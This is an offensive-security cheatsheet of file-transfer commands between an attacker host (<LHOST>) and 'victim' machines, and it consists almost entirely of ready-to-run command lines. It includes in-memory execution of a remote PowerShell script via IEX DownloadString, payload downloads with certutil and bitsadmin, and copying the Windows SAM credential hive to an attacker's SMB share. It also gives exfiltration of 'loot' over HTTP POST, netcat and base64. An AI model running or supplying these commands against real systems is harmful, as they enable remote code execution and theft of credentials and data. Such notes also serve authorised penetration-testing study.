
## 📦 File Transfer Cheatsheet

> [!ABSTRACT]
> **TRANSFER LOOP**
> Choose the simplest working transport: HTTP, SMB, PowerShell, certutil/BITS, SCP, netcat, or Base64.
>


### [ ] Linux → Windows (Download on victim)

> [!EXAMPLE]
> **Linux → Windows (Download on victim)**
>
```
# PowerShell:
IEX(New-Object Net.WebClient).DownloadString('http://<LHOST>/shell.ps1')  # execute in memory
(New-Object Net.WebClient).DownloadFile('http://<LHOST>/file.exe','C:\Temp\file.exe')
Invoke-WebRequest -Uri http://<LHOST>/file.exe -OutFile C:\Temp\file.exe
wget http://<LHOST>/file.exe -OutFile C:\Temp\file.exe  # PS alias

# Certutil (often available, sometimes flagged):
certutil -urlcache -split -f http://<LHOST>/file.exe C:\Temp\file.exe

# BITS:
bitsadmin /transfer job /download /priority normal http://<LHOST>/file.exe C:\Temp\file.exe

# SMB (set up server on attacker):
impacket-smbserver share . -smb2support
# Windows copy:
copy \\<LHOST>\share\file.exe C:\Temp\
# Or map drive:
net use Z: \\<LHOST>\share
copy Z:\file.exe C:\Temp\

```


### [ ] Windows → Linux (Exfil from victim)

> [!EXAMPLE]
> **Windows → Linux (Exfil from victim)**
>
```
# SMB (upload to attacker's share):
# Attacker: impacket-smbserver share . -smb2support -username user -password pass
copy C:\Windows\System32\config\SAM \\<LHOST>\share\SAM

# HTTP POST (if attacker has upload server):
# Attacker: python3 uploadserver.py (pip install uploadserver)
Invoke-WebRequest -Uri http://<LHOST>/upload -Method POST \
    -InFile C:\loot\dump.zip -ContentType "application/octet-stream"

# Base64 encode → copy paste:
[System.Convert]::ToBase64String([System.IO.File]::ReadAllBytes("C:\file.txt"))
# Attacker decode:
echo '<BASE64_STRING>' | base64 -d > file.txt

# Netcat:
# Attacker: nc -lvnp 9001 > file.exe
# Victim: nc.exe <LHOST> 9001 < C:\file.exe

```


### [ ] Linux → Linux

> [!EXAMPLE]
> **Linux → Linux**
>
```
# Python HTTP server:
python3 -m http.server 80
wget http://<LHOST>/file
curl http://<LHOST>/file -o file

# SCP:
scp file.txt user@<TARGET_IP>:/tmp/

# Netcat:
# Receiver: nc -lvnp 4444 > file
# Sender:   nc <RECEIVER_IP> 4444 < file

# Base64:
base64 -w0 file.exe   # encode
echo '<BASE64_STRING>' | base64 -d > file.exe  # decode

```


---

